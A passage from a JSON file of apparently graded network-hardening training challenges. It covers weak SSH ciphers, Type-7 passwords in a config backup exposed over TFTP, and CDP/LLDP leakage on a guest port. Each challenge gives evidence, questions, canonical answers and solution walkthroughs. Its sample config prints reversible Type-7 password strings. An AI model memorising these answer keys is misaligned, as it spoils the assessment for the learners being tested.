        "content": "2026-12-10T12:15:01Z FINDING HIGH: SSH-1.99 banner allows SSHv1 protocol downgrade on 10.99.0.14:22\n2026-12-10T12:15:02Z FINDING MEDIUM: Weak ciphers (3des-cbc, aes128-cbc) and weak MACs (hmac-md5, hmac-sha1) negotiated\n2026-12-10T12:15:03Z FINDING MEDIUM: Diffie-Hellman minimum key size 1024 bits is below 2048-bit minimum"
      },
      {
        "id": "ev-4",
        "label": "Corporate Cryptographic Baseline",
        "category": "Architecture Standard",
        "formatHint": "text",
        "sourceDevice": "infosec-policy",
        "content": "Mandatory SSH Baseline: SSHv2 strictly (`ip ssh version 2`), DH min >= 2048 bits (`ip ssh dh min size 2048`),\nAEAD/CTR ciphers (`aes256-ctr` / `aes128-ctr`), and SHA-2 MACs (`hmac-sha2-256`, `hmac-sha2-512`), max retries <= 3."
      }
    ],
    "topology": {
      "summary": "Vulnerability scanner probes rtr-core-04 SSH service on tcp/22 across management segment.",
      "nodes": [
        {
          "id": "scan",
          "label": "nessus-01",
          "type": "server",
          "ipOrCidr": "10.99.2.30",
          "zone": "Security Tools",
          "evidenceIds": [
            "ev-3"
          ]
        },
        {
          "id": "rtr",
          "label": "rtr-core-04",
          "type": "router",
          "ipOrCidr": "10.99.0.14",
          "zone": "Core Mgmt",
          "evidenceIds": [
            "ev-1",
            "ev-2",
            "ev-3"
          ]
        }
      ],
      "links": [
        {
          "from": "scan",
          "to": "rtr",
          "label": "SSH Handshake Audit",
          "protocol": "TCP/22"
        }
      ]
    },
    "hints": [
      "Notice \"SSH Enabled - version 1.99\" in ev-2 means SSHv1 compatibility fallback is still active because strict protocol version enforcement was never configured.",
      "Compare ev-2 algorithms (`aes128-cbc`, `3des-cbc`, `hmac-md5`, `hmac-sha1`, `DH 1024`) against ev-4 baseline.",
      "Enforce `ip ssh version 2`, `ip ssh dh min size 2048`, CTR/GCM ciphers, SHA-2 MACs, and tighten retries/timeout."
    ],
    "investigationFields": [
      {
        "id": "target_device_ip",
        "label": "Non-Compliant Core Router IP",
        "prompt": "Select the management IP of rtr-core-04 flagged by the scanner.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "ip-10-99-0-14",
            "label": "10.99.0.14"
          },
          {
            "id": "ip-10-99-2-30",
            "label": "10.99.2.30"
          },
          {
            "id": "ip-10-99-0-1",
            "label": "10.99.0.1"
          },
          {
            "id": "ip-10-99-2-14",
            "label": "10.99.2.14"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "audited_port",
        "label": "Audited SSH Protocol & Port",
        "prompt": "Select the protocol and port audited in the security scanner handshake log.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "port-tcp-22",
            "label": "tcp/22"
          },
          {
            "id": "port-tcp-23",
            "label": "tcp/23"
          },
          {
            "id": "port-tcp-443",
            "label": "tcp/443"
          },
          {
            "id": "port-udp-22",
            "label": "udp/22"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "enforce_v2_cmd",
        "label": "IOS-XE Command to Disable SSHv1 Fallback",
        "prompt": "Select the global config command that changes SSH version 1.99 to strict SSHv2.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "cmd-ssh-v2",
            "label": "ip ssh version 2"
          },
          {
            "id": "cmd-ssh-v1",
            "label": "ip ssh version 1"
          },
          {
            "id": "cmd-no-ssh-v2",
            "label": "no ip ssh version 2"
          },
          {
            "id": "cmd-transport-v2",
            "label": "transport input sshv2"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "hardening_controls",
        "label": "Required SSH Cryptographic Fixes",
        "prompt": "Select all required fixes to satisfy the Corporate Cryptographic Baseline.",
        "type": "multi_select",
        "weight": 35,
        "required": true,
        "options": [
          {
            "id": "set_ssh_v2",
            "label": "Enable strict SSHv2"
          },
          {
            "id": "upgrade_dh_2048",
            "label": "Raise Diffie-Hellman minimum group size (`ip ssh dh min size 2048`)"
          },
          {
            "id": "enforce_ctr_sha2",
            "label": "Replace CBC/MD5/SHA1 with AES-CTR ciphers and hmac-sha2-256 / hmac-sha2-512"
          },
          {
            "id": "reduce_retries",
            "label": "Reduce authentication-retries from 5 to <= 3 and shorten timeout"
          },
          {
            "id": "enable_telnet_backup",
            "label": "Keep SSH 1.99 and 3des-cbc for compatibility"
          }
        ],
        "expectedSelectionCount": 4
      }
    ],
    "gradingRules": [
      {
        "fieldId": "target_device_ip",
        "canonicalAnswer": "ip-10-99-0-14",
        "optionExplanations": {
          "ip-10-99-0-14": "The handshake audit log explicitly targets `rtr-core-04` at destination IP `10.99.0.14:22`.",
          "ip-10-99-2-30": "`10.99.2.30` is the security scanner source IP, not `rtr-core-04`.",
          "ip-10-99-0-1": "`10.99.0.1` is not the management IP audited in the handshake log.",
          "ip-10-99-2-14": "`10.99.2.14` does not appear in the evidence artifacts."
        },
        "missedGuidance": "Read the scanned target IP in ev-3."
      },
      {
        "fieldId": "audited_port",
        "canonicalAnswer": "port-tcp-22",
        "optionExplanations": {
          "port-tcp-22": "The scanner tested SSH banner and cipher negotiation on `10.99.0.14:22` over TCP.",
          "port-tcp-23": "Port 23 is Telnet, not the audited SSH service.",
          "port-tcp-443": "Port 443 is HTTPS, not the SSH handshake audited here.",
          "port-udp-22": "SSH runs exclusively over TCP, not UDP."
        },
        "missedGuidance": "SSH runs on TCP port 22."
      },
      {
        "fieldId": "enforce_v2_cmd",
        "canonicalAnswer": "cmd-ssh-v2",
        "optionExplanations": {
          "cmd-ssh-v2": "`ip ssh version 2` disables SSHv1 compatibility (1.99) and enforces strict SSHv2 globally on IOS-XE.",
          "cmd-ssh-v1": "`ip ssh version 1` forces deprecated SSHv1 instead of disabling it.",
          "cmd-no-ssh-v2": "Negating version 2 reverts IOS-XE back to 1.99 dual-mode fallback.",
          "cmd-transport-v2": "`transport input sshv2` is not valid IOS-XE line syntax; SSH version is set globally with `ip ssh version 2`."
        },
        "missedGuidance": "Re-examine the evidence artifacts to determine the exact vendor configuration directive required to safely remediate this condition."
      },
      {
        "fieldId": "hardening_controls",
        "canonicalAnswer": [
          "set_ssh_v2",
          "upgrade_dh_2048",
          "enforce_ctr_sha2",
          "reduce_retries"
        ],
        "optionExplanations": {
          "set_ssh_v2": "Strict SSHv2 eliminates SSHv1 protocol downgrade flaws required by the cryptographic baseline.",
          "upgrade_dh_2048": "Raising minimum DH modulus to 2048 bits prevents Logjam-style small-group key exchange weakness.",
          "enforce_ctr_sha2": "Modern AES-CTR ciphers and SHA-2 HMACs replace deprecated CBC, MD5, and SHA-1 algorithms.",
          "reduce_retries": "Lowering auth retries to <= 3 and shortening idle timeout limits brute-force exposure per baseline.",
          "enable_telnet_backup": "Retaining SSH 1.99 and `3des-cbc` directly violates the Corporate Cryptographic Baseline."
        },
        "missedGuidance": "Apply all four baseline requirements from ev-4 (v2, DH 2048, AES-CTR + SHA2, <=3 retries)."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "target_device_ip": "ip-10-99-0-14",
        "audited_port": "port-tcp-22",
        "enforce_v2_cmd": "cmd-ssh-v2",
        "hardening_controls": [
          "set_ssh_v2",
          "upgrade_dh_2048",
          "enforce_ctr_sha2",
          "reduce_retries"
        ]
      },
      "incidentSummary": "rtr-core-04 advertised SSH 1.99 (permitting SSHv1 downgrade), weak 1024-bit DH, CBC ciphers (`3des-cbc`, `aes128-cbc`), and legacy MACs (`hmac-md5`, `hmac-sha1`).",
      "rootCause": "Default/legacy SSH configuration omitted `ip ssh version 2` and explicitly pinned weak CBC/MD5/SHA1 algorithms.",
      "supportingEvidence": [
        {
          "artifactId": "ev-2",
          "artifactLabel": "show ip ssh Output",
          "finding": "Reports version 1.99, DH 1024, 3des-cbc/aes128-cbc, and hmac-sha1/md5.",
          "supportsConclusion": "Violates all four corporate crypto baseline controls."
        }
      ],
      "stepByStepWalkthrough": [
        "Inspect `show ip ssh` (ev-2) and scanner findings (ev-3).",
        "Apply `ip ssh version 2`, `ip ssh dh min size 2048`, `ip ssh server algorithm encryption aes256-ctr aes128-ctr`, `ip ssh server algorithm mac hmac-sha2-512 hmac-sha2-256`, and `ip ssh authentication-retries 3`."
      ],
      "containmentSteps": [
        "Verify VTY `access-class` restricts tcp/22 to management bastions while pushing config update."
      ],
      "remediationSteps": [
        "Push hardened SSH crypto profile across all network infrastructure."
      ],
      "verificationSteps": [
        "Run `show ip ssh` and re-scan with nessus-01 to verify SSHv2-only and modern CTR/SHA2 negotiation."
      ],
      "keyTakeaways": [
        "SSH version 1.99 still accepts SSHv1 clients unless locked down with `ip ssh version 2`.",
        "Always replace CBC/3DES/MD5/SHA1 with AES-CTR/GCM and SHA-2."
      ],
      "mitreTechniques": [
        "T1040 - Network Sniffing",
        "T1557 - Adversary-in-the-Middle"
      ],
      "references": [
        {
          "title": "NIST SP 800-131A Rev. 2 — Cryptographic Algorithm Transitions",
          "identifier": "NIST-800-131Ar2"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ndh-05",
    "incidentId": "INC-ACA-NDH-05",
    "topicSlug": "network-device-hardening",
    "orderInTopic": 5,
    "title": "Startup Config Backup Exposure: Type-7 Secrets, Unguarded AUX & Password Recovery",
    "difficulty": "Medium",
    "severity": "High",
    "environment": "Branch Aggregation Router & TFTP Archive",
    "estimatedMinutes": 15,
    "tags": [
      "type-7-encryption",
      "aux-port",
      "password-recovery",
      "tftp-leak"
    ],
    "learningObjectives": [
      "Spot insecure `password 7` credentials stored even when `service password-encryption` is enabled",
      "Identify physical/console exposure via unconfigured `line aux 0` and unhardened `banner`/`con 0` timeouts",
      "Replace plaintext/type-7 secrets with `secret` (SHA256/scrypt) and lock down unused physical ports"
    ],
    "briefing": "During an internal repository audit, a backup copy of `rtr-site-08` startup-config was found readable on legacy TFTP host 10.15.8.20. The team assumed `service password-encryption` protected all device passwords inside backups.",
    "objective": "Review the backed-up startup configuration, TFTP access log, and physical console/AUX audit to uncover every credential and physical-plane hardening failure.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "rtr-site-08 Extracted Startup Config Backup",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "rtr-site-08",
        "content": "service password-encryption\n!\nenable password 7 02050D480809\nusername netbackup privilege 15 password 7 110A1016141D\n!\nline con 0\n exec-timeout 0 0\n login local\nline aux 0\n transport input all\n password 7 070C285F4D06\n login"
      },
      {
        "id": "ev-2",
        "label": "Legacy Backup Server TFTP Log (10.15.8.20)",
        "category": "Server Logs",
        "formatHint": "syslog",
        "sourceDevice": "tftp-bak-01",
        "timezone": "UTC",
        "content": "2026-12-10T14:30:12Z tftp-bak-01 tftpd[301]: Read request for rtr-site-08-confg from 10.15.22.41 ALLOWED (no auth in TFTP)"
      },
      {
        "id": "ev-3",
        "label": "Offline Security Audit Summary",
        "category": "Security Audit",
        "formatHint": "text",
        "sourceDevice": "sec-audit-01",
        "content": "1. `service password-encryption` applies Type-7 (reversible Vigenere), NOT a one-way cryptographic hash.\n2. Both `enable password 7` and `username netbackup password 7` cracked instantaneously offline.\n3. `line con 0` has `exec-timeout 0 0` (never locks idle terminal) and `line aux 0` allows modem/serial login via Type-7 line password."
      },
      {
        "id": "ev-4",
        "label": "Enterprise Backup & Hardening Standard",
        "category": "Architecture Standard",
        "formatHint": "text",
        "sourceDevice": "cmdb-sec",
        "content": "Device config backups must use SCP/SFTP/HTTPS—never unauthenticated TFTP (udp/69).\nAll privileged passwords must use `enable secret` / `username ... algorithm-type scrypt secret`.\nDisable `line aux 0` (`no exec`, `transport input none`) and enforce `exec-timeout 5 0` on console/VTY."
      }
    ],
    "topology": {
      "summary": "Branch router rtr-site-08 archives configurations to backup server tftp-bak-01 on the operations VLAN.",
      "nodes": [
        {
          "id": "ws",
          "label": "Workstation 10.15.22.41",
          "type": "endpoint",
          "ipOrCidr": "10.15.22.41",
          "zone": "Internal LAN",
          "evidenceIds": [
            "ev-2"
          ]
        },
        {
          "id": "tftp",
          "label": "tftp-bak-01",
          "type": "server",
          "ipOrCidr": "10.15.8.20",
          "zone": "Mgmt Backup",
          "evidenceIds": [
            "ev-2",
            "ev-4"
          ]
        },
        {
          "id": "rtr",
          "label": "rtr-site-08",
          "type": "router",
          "ipOrCidr": "10.15.0.8",
          "zone": "Site Edge",
          "evidenceIds": [
            "ev-1",
            "ev-3"
          ]
        }
      ],
      "links": [
        {
          "from": "rtr",
          "to": "tftp",
          "label": "Config Archive",
          "protocol": "UDP/69"
        },
        {
          "from": "ws",
          "to": "tftp",
          "label": "UDP/69 TFTP Session",
          "protocol": "UDP/69"
        }
      ]
    },
    "hints": [
      "Check why `service password-encryption` failed to protect credentials in ev-1/ev-3: it produces reversible Type-7 strings.",
      "Check ev-2 to identify both the unauthenticated backup protocol (UDP/69 TFTP) and the client IP `10.15.22.41` that pulled the file.",
      "Remember `exec-timeout 0 0` on `line con 0` leaves an open privileged session indefinitely if an admin walks away."
    ],
    "investigationFields": [
      {
        "id": "backup_protocol",
        "label": "Insecure Config Archive Protocol & Port",
        "prompt": "Which unauthenticated protocol and port exposed the config backup on 10.15.8.20?",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "proto-udp-69",
            "label": "udp/69 (TFTP)"
          },
          {
            "id": "proto-tcp-22",
            "label": "tcp/22 (SCP/SFTP)"
          },
          {
            "id": "proto-tcp-21",
            "label": "tcp/21 (FTP)"
          },
          {
            "id": "proto-udp-161",
            "label": "udp/161 (SNMP)"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "downloader_ip",
        "label": "Unauthorized Client Reading Backup File",
        "prompt": "Which workstation IP downloaded `rtr-site-08-confg` from tftp-bak-01?",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "dl-10-15-22-41",
            "label": "10.15.22.41"
          },
          {
            "id": "dl-10-15-8-20",
            "label": "10.15.8.20"
          },
          {
            "id": "dl-10-15-22-1",
            "label": "10.15.22.1"
          },
          {
            "id": "dl-10-15-8-1",
            "label": "10.15.8.1"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "weak_crypto_directive",
        "label": "Why `service password-encryption` Failed to Protect Secrets",
        "prompt": "Why did `service password-encryption` fail to protect `enable password` and `username password`?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "reason-type7-vigenere",
            "label": "service password-encryption uses reversible Type-7 Vigenere obfuscation instead of cryptographic hashing like secret/scrypt"
          },
          {
            "id": "reason-only-vty",
            "label": "service password-encryption only encrypts BGP neighbor keys and ignores local users"
          },
          {
            "id": "reason-tftp-strips",
            "label": "TFTP automatically decrypts scrypt hashes during file transfer"
          },
          {
            "id": "reason-reboot-clears",
            "label": "service password-encryption disables itself after every router reload"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "remediation_actions",
        "label": "Complete Configuration & Transport Remediation",
        "prompt": "Select all required hardening fixes.",
        "type": "multi_select",
        "weight": 35,
        "required": true,
        "options": [
          {
            "id": "upgrade_secrets",
            "label": "Replace `enable password 7` and `password 7` with `enable secret` and `algorithm-type scrypt secret` (and rotate passwords)"
          },
          {
            "id": "replace_tftp_scp",
            "label": "Decommission unauthenticated TFTP backups in favor of encrypted SCP/SFTP/Ansible Vault"
          },
          {
            "id": "lock_con_aux",
            "label": "Set `exec-timeout 5 0` on console/VTY and `transport input none` / `no exec` on `line aux 0`"
          },
          {
            "id": "leave_timeout_zero",
            "label": "Keep `exec-timeout 0 0` on console so sessions never expire"
          },
          {
            "id": "rely_on_type7",
            "label": "Re-run `service password-encryption` on the existing passwords without rotating them"
          }
        ],
        "expectedSelectionCount": 3
      }
    ],
    "gradingRules": [
      {
        "fieldId": "backup_protocol",
        "canonicalAnswer": "proto-udp-69",
        "optionExplanations": {
          "proto-udp-69": "The backup server log shows `rtr-site-08-confg` served over unauthenticated TFTP (`udp/69`).",
          "proto-tcp-22": "SCP/SFTP (`tcp/22`) is the encrypted replacement required by the standard, not the exposed legacy protocol.",
          "proto-tcp-21": "FTP (`tcp/21`) is not the protocol shown in the `tftp-bak-01` log.",
          "proto-udp-161": "SNMP (`udp/161`) was not used to download the startup config archive."
        },
        "missedGuidance": "Re-examine the evidence artifacts and specify both the transport protocol and port number (e.g., tcp/<port> or udp/<port>)."
      },
      {
        "fieldId": "downloader_ip",
        "canonicalAnswer": "dl-10-15-22-41",
        "optionExplanations": {
          "dl-10-15-22-41": "The TFTP server log records a RRQ download of `rtr-site-08-confg` from unauthorized client `10.15.22.41`.",
          "dl-10-15-8-20": "`10.15.8.20` is `tftp-bak-01` itself, the legacy backup server hosting the file.",
          "dl-10-15-22-1": "`10.15.22.1` did not request the backup file in the TFTP log.",
          "dl-10-15-8-1": "`10.15.8.1` does not appear as a TFTP client in the log."
        },
        "missedGuidance": "Read the TFTP client IP in ev-2."
      },
      {
        "fieldId": "weak_crypto_directive",
        "canonicalAnswer": "reason-type7-vigenere",
        "optionExplanations": {
          "reason-type7-vigenere": "`service password-encryption` applies Cisco Type-7 Vigenere obfuscation, which anyone with the config file can decode instantly offline.",
          "reason-only-vty": "`service password-encryption` does obfuscate local `username password` and `enable password` entries, just with a broken reversible cipher.",
          "reason-tftp-strips": "TFTP transfers files verbatim in plaintext; it cannot reverse a strong one-way hash like scrypt.",
          "reason-reboot-clears": "The directive persists across reloads; the flaw is cryptographic reversibility, not persistence."
        },
        "missedGuidance": "Explain that Type-7 is reversible obfuscation and must be replaced with one-way `secret` / `scrypt`."
      },
      {
        "fieldId": "remediation_actions",
        "canonicalAnswer": [
          "upgrade_secrets",
          "replace_tftp_scp",
          "lock_con_aux"
        ],
        "optionExplanations": {
          "upgrade_secrets": "Migrating to scrypt `secret` entries and rotating all exposed passwords eliminates offline Type-7 recovery.",
          "replace_tftp_scp": "Replacing unauthenticated TFTP with authenticated, encrypted SCP/SFTP prevents unauthorized backup downloads.",
          "lock_con_aux": "Enforcing idle timeouts on console/VTY and disabling `line aux 0` closes physical/serial persistence paths.",
          "leave_timeout_zero": "Leaving `exec-timeout 0 0` allows unattended console sessions to remain logged in indefinitely.",
          "rely_on_type7": "Re-running `service password-encryption` still produces trivially reversible Type-7 strings and leaves compromised credentials active."
        },
        "missedGuidance": "Upgrade secrets, replace TFTP with SCP/SFTP, and harden console timeout + AUX port."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "backup_protocol": "proto-udp-69",
        "downloader_ip": "dl-10-15-22-41",
        "weak_crypto_directive": "reason-type7-vigenere",
        "remediation_actions": [
          "upgrade_secrets",
          "replace_tftp_scp",
          "lock_con_aux"
        ]
      },
      "incidentSummary": "Workstation 10.15.22.41 downloaded rtr-site-08’s startup config from unauthenticated TFTP server 10.15.8.20 (udp/69), instantly decoding `password 7` entries for `enable` and `netbackup`; console/AUX lines were also unhardened.",
      "rootCause": "Unauthenticated TFTP backup storage exposed a config file containing reversible Type-7 secrets, combined with `exec-timeout 0 0` on console and an enabled AUX transport.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "Startup Config Backup",
          "finding": "Contains `enable password 7`, `username ... password 7`, `exec-timeout 0 0`, and enabled AUX login.",
          "supportsConclusion": "Reveals weak credential & line hygiene."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "TFTP Log",
          "finding": "10.15.22.41 read `rtr-site-08-confg` over unauthenticated TFTP.",
          "supportsConclusion": "Confirms credential material disclosure."
        }
      ],
      "stepByStepWalkthrough": [
        "Review ev-2 to confirm TFTP (udp/69) exposure to 10.15.22.41.",
        "Inspect ev-1 & ev-3 to understand Type-7 reversible passwords and idle console/AUX risks.",
        "Rotate secrets using type-9 `scrypt`, migrate config backups to SCP/SFTP, and lock down `con 0` and `aux 0`."
      ],
      "containmentSteps": [
        "Shut down TFTP on 10.15.8.20, purge exposed config backups, and rotate `netbackup` and `enable` credentials immediately."
      ],
      "remediationSteps": [
        "Use `enable secret` and `username ... algorithm-type scrypt secret`.",
        "Configure `line con 0` with `exec-timeout 5 0` and `line aux 0` with `no exec` + `transport input none`."
      ],
      "verificationSteps": [
        "Confirm zero `password 7` lines exist in `show running-config` and UDP/69 is closed on backup host."
      ],
      "keyTakeaways": [
        "`service password-encryption` only obfuscates casual shoulder-surfing—never store real secrets with `password 7`.",
        "Never transfer device configurations over cleartext, unauthenticated TFTP."
      ],
      "mitreTechniques": [
        "T1552.001 - Unsecured Credentials: Credentials In Files"
      ],
      "references": [
        {
          "title": "CIS Cisco IOS Benchmark — Passwords, AUX & Console Timeout",
          "identifier": "CIS-IOS-HARDENING"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ndh-06",
    "incidentId": "INC-ACA-NDH-06",
    "topicSlug": "network-device-hardening",
    "orderInTopic": 6,
    "title": "CDP & LLDP Discovery Protocol Leakage on Untrusted Access Ports",
    "difficulty": "Medium",
    "severity": "Medium",
    "environment": "Enterprise Lobby & Partner Edge Switch",
    "estimatedMinutes": 15,
    "tags": [
      "cdp",
      "lldp",
      "discovery-leakage",
      "layer2-hardening"
    ],
    "learningObjectives": [
      "Identify sensitive reconnaissance metadata broadcast by CDP and LLDP (IOS versions, management IPs, native VLANs, device models)",
      "Disable discovery protocols selectively on untrusted/guest-facing interfaces while preserving VoIP/uplink visibility",
      "Spot downstream attacks triggered by harvested firmware/management plane metadata"
    ],
    "briefing": "Lobby guest monitoring detected an unknown device attached to a public lobby wall jack harvesting infrastructure topology—followed 20 minutes later by targeted SSH and IOS-XE version-specific exploit probes aimed at the switch management IP.",
    "objective": "Analyze the switch configuration, LLDP/CDP packet decode captured at the lobby port, and switch syslog to pinpoint the leaked management plane attributes and apply per-interface hardening.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "sw-lobby-01 Global & Interface Config",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "sw-lobby-01",
        "content": "cdp run\nlldp run\n!\ninterface GigabitEthernet1/0/1\n description Uplink to Core\n switchport mode trunk\n!\ninterface GigabitEthernet1/0/12\n description VoIP Desk Phones (Requires CDP/LLDP-MED)\n switchport voice vlan 120\n!\ninterface GigabitEthernet1/0/24\n description Public Lobby Guest Port\n switchport access vlan 900\n switchport mode access"
      },
      {
        "id": "ev-2",
        "label": "Wire Capture on Lobby Port Gi1/0/24",
        "category": "PCAP Summary",
        "formatHint": "pcap",
        "sourceDevice": "tap-lobby-24",
        "content": "Frame 12: 00:1a:2b:3c:4d:01 -> 01:00:0c:cc:cc:cc (CDP v2)\n  Device-ID: sw-lobby-01.corp.internal\n  Management-Address: 10.90.0.12\n  Platform: cisco C9300-48P | IOS-XE Software Version 17.3.1\n  Native VLAN: 1 | Port-ID: GigabitEthernet1/0/24\nFrame 19: 00:1a:2b:3c:4d:01 -> 01:80:c2:00:00:0e (LLDP)\n  System Name: sw-lobby-01 | Mgmt IP: 10.90.0.12 | System Desc: C9300 IOS-XE 17.3.1"
      },
      {
        "id": "ev-3",
        "label": "sw-lobby-01 Port & Management Logs",
        "category": "Device Logs",
        "formatHint": "syslog",
        "sourceDevice": "sw-lobby-01",
        "timezone": "UTC",
        "content": "2026-12-10T16:05:00Z sw-lobby-01 %LINK-3-UPDOWN: Interface GigabitEthernet1/0/24, changed state to up (Client IP 192.168.90.55)\n2026-12-10T16:25:14Z sw-lobby-01 %SEC_LOGIN-4-LOGIN_FAILED: Login failed [Source: 192.168.90.55] -> 10.90.0.12:22"
      },
      {
        "id": "ev-4",
        "label": "VoIP & Discovery Architecture Note",
        "category": "Architecture Standard",
        "formatHint": "text",
        "sourceDevice": "netops-std",
        "content": "Do NOT disable CDP/LLDP globally on switches serving VoIP phones (Gi1/0/12).\nDisable CDP and LLDP per-interface (`no cdp enable`, `no lldp transmit`, `no lldp receive`) on all guest, lobby, and untrusted edge ports."
      }
    ],
    "topology": {
      "summary": "Lobby access switch sw-lobby-01 connects guest wall jacks, VoIP phones, and the management subnet.",
      "nodes": [
        {
          "id": "guest",
          "label": "Lobby Guest Device",
          "type": "endpoint",
          "ipOrCidr": "192.168.90.55",
          "zone": "VLAN 900 Guest",
          "evidenceIds": [
            "ev-2",
            "ev-3"
          ]
        },
        {
          "id": "sw",
          "label": "sw-lobby-01",
          "type": "switch",
          "ipOrCidr": "10.90.0.12",
          "zone": "Lobby IDF",
          "evidenceIds": [
            "ev-1",
            "ev-2",
            "ev-3"
          ]
        }
      ],
      "links": [
        {
          "from": "guest",
          "to": "sw",
          "label": "Gi1/0/24 (VLAN 900)",
          "protocol": "CDP / LLDP / SSH"
        }
      ]
    },
    "hints": [
      "Examine the wire capture in ev-2 to see which switch port broadcasted passive CDP/LLDP frames disclosing the IOS-XE version and management address.",
      "Check ev-4 before recommending a global `no cdp run`: VoIP phones on Gi1/0/12 require CDP/LLDP-MED!",
      "Therefore, harden interface `Gi1/0/24` individually with `no cdp enable`, `no lldp transmit`, and `no lldp receive` (plus isolate guest VLAN 900 from reaching management IP 10.90.0.12)."
    ],
    "investigationFields": [
      {
        "id": "leaking_interface",
        "label": "Untrusted Port Leaking Discovery Frames",
        "prompt": "Which switch port broadcasted CDP/LLDP metadata to the lobby guest?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "if-gi1-0-24",
            "label": "Gi1/0/24"
          },
          {
            "id": "if-gi1-0-1",
            "label": "Gi1/0/1"
          },
          {
            "id": "if-gi1-0-12",
            "label": "Gi1/0/12"
          },
          {
            "id": "if-vlan900",
            "label": "Vlan900"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "leaked_mgmt_ip",
        "label": "Disclosed Switch Management IP",
        "prompt": "Which management IP address was disclosed inside the CDP/LLDP frames and subsequently probed?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "ip-10-90-0-12",
            "label": "10.90.0.12"
          },
          {
            "id": "ip-192-168-90-55",
            "label": "192.168.90.55"
          },
          {
            "id": "ip-10-90-0-1",
            "label": "10.90.0.1"
          },
          {
            "id": "ip-192-168-90-1",
            "label": "192.168.90.1"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "interface_cdp_fix",
        "label": "Per-Interface IOS-XE Command to Disable CDP",
        "prompt": "Select the IOS-XE interface command to disable CDP on the exposed lobby port without breaking VoIP phones on other ports.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "cmd-no-cdp-enable",
            "label": "no cdp enable"
          },
          {
            "id": "cmd-no-cdp-run",
            "label": "no cdp run"
          },
          {
            "id": "cmd-cdp-holdtime",
            "label": "cdp holdtime 10"
          },
          {
            "id": "cmd-no-lldp-run",
            "label": "no lldp run"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "hardening_controls",
        "label": "Non-Disruptive Remediation Plan",
        "prompt": "Select all required controls to stop neighbor discovery leaks on guest ports while keeping VoIP operational.",
        "type": "multi_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "disable_cdp_int",
            "label": "Disable CDP per-interface on the public lobby guest port"
          },
          {
            "id": "disable_lldp_int",
            "label": "Configure `no lldp transmit` and `no lldp receive` on the public lobby guest port"
          },
          {
            "id": "acl_guest_to_mgmt",
            "label": "Block VLAN 900 guest subnet from reaching management subnet 10.90.0.0/24"
          },
          {
            "id": "global_no_cdp_lldp",
            "label": "Run global `no cdp run` and `no lldp run` across the switch"
          },
          {
            "id": "move_mgmt_vlan900",
            "label": "Move the switch management SVI into guest VLAN 900 for simplicity"
          }
        ],
        "expectedSelectionCount": 3
      }
    ],
    "gradingRules": [
      {
        "fieldId": "leaking_interface",
        "canonicalAnswer": "if-gi1-0-24",
        "optionExplanations": {
          "if-gi1-0-24": "The switch config and lobby wire capture confirm `GigabitEthernet1/0/24` (Lobby Guest port) leaked CDP and LLDP discovery frames.",
          "if-gi1-0-1": "`Gi1/0/1` is the trunk uplink port, not the public lobby guest port.",
          "if-gi1-0-12": "`Gi1/0/12` serves a corporate VoIP phone that legitimately requires discovery protocols.",
          "if-vlan900": "CDP and LLDP operate at Layer 2 per physical switchport (`Gi1/0/24`), not on an SVI."
        },
        "missedGuidance": "Identify the public lobby port in ev-1, ev-2, and ev-3."
      },
      {
        "fieldId": "leaked_mgmt_ip",
        "canonicalAnswer": "ip-10-90-0-12",
        "optionExplanations": {
          "ip-10-90-0-12": "The wire capture on `Gi1/0/24` advertised management IP `10.90.0.12`, which the guest host then probed over SSH/HTTP.",
          "ip-192-168-90-55": "`192.168.90.55` is the lobby guest client IP that captured the frames and probed the switch.",
          "ip-10-90-0-1": "`10.90.0.1` was not the switch management IP advertised in the CDP/LLDP payload.",
          "ip-192-168-90-1": "`192.168.90.1` is not the disclosed management IP of `sw-lobby-01`."
        },
        "missedGuidance": "Read Management-Address in ev-2."
      },
      {
        "fieldId": "interface_cdp_fix",
        "canonicalAnswer": "cmd-no-cdp-enable",
        "optionExplanations": {
          "cmd-no-cdp-enable": "`no cdp enable` suppresses CDP strictly on `Gi1/0/24` while leaving global CDP operational for VoIP ports like `Gi1/0/12`.",
          "cmd-no-cdp-run": "Running `no cdp run` globally disables CDP across the entire switch, breaking VoIP phone provisioning on other ports.",
          "cmd-cdp-holdtime": "Shortening holdtime still broadcasts CDP frames containing management IP and IOS version metadata.",
          "cmd-no-lldp-run": "Running `no lldp run` globally disables LLDP everywhere and does not stop CDP beacons."
        },
        "missedGuidance": "Re-examine the evidence artifacts to determine the exact vendor configuration directive required to safely remediate this condition."
      },
      {
        "fieldId": "hardening_controls",
        "canonicalAnswer": [
          "disable_cdp_int",
          "disable_lldp_int",
          "acl_guest_to_mgmt"
        ],
        "optionExplanations": {
          "disable_cdp_int": "Per-interface `no cdp enable` stops CDP disclosures on untrusted lobby ports without impacting VoIP.",
